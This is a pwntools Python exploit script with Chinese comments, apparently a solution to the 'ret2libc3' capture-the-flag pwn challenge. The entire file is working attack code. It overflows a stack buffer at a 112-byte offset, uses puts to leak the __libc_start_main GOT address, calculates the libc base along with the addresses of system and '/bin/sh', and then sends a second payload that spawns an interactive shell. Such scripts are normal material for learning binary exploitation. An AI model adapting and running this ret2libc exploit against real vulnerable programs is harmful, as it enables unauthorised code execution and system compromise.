from pwn import *

# 设置架构和日志级别
context.arch = 'i386'
context.log_level = 'debug'

# 1. 加载程序和本地 libc
elf = ELF('./ret2libc3')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

# 2. 获取关键地址
puts_plt = 0x08048460
libc_start_main_got = elf.got['__libc_start_main']
start_addr = elf.symbols['_start']

# 3. 第一次攻击：泄露 __libc_start_main 的真实地址
payload1 = flat(
    b'A' * 112,             # 偏移
    puts_plt,               # 调用 puts 打印
    start_addr,             # puts 执行完后，返回到 _start 重新开始程序
    libc_start_main_got     # puts 的参数：要打印的 GOT 地址
)

p = process('./ret2libc3')
p.recvuntil(b"Can you find it !?") # 接收提示信息，准备发送
p.sendline(payload1)

# 4. 接收泄露的地址（puts 会输出这个地址的原始字节）
# 注意：puts 会连带着输出一个换行符，所以要接收 4 个字节然后解包
leaked_addr = u32(p.recv(4))
log.success(f"Leaked __libc_start_main address: {hex(leaked_addr)}")

# 5. 计算 system 和 /bin/sh 的真实地址
libc_base = leaked_addr - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

log.success(f"Libc base: {hex(libc_base)}")
log.success(f"System address: {hex(system_addr)}")
log.success(f"/bin/sh address: {hex(binsh_addr)}")

# 6. 第二次攻击：调用 system("/bin/sh")
payload2 = flat(
    b'A' * 112,             # 偏移
    system_addr,            # 覆盖返回地址为 system
    b'B' * 4,               # system 的假返回地址
    binsh_addr              # system 的参数
)

p.sendline(payload2)
p.interactive()
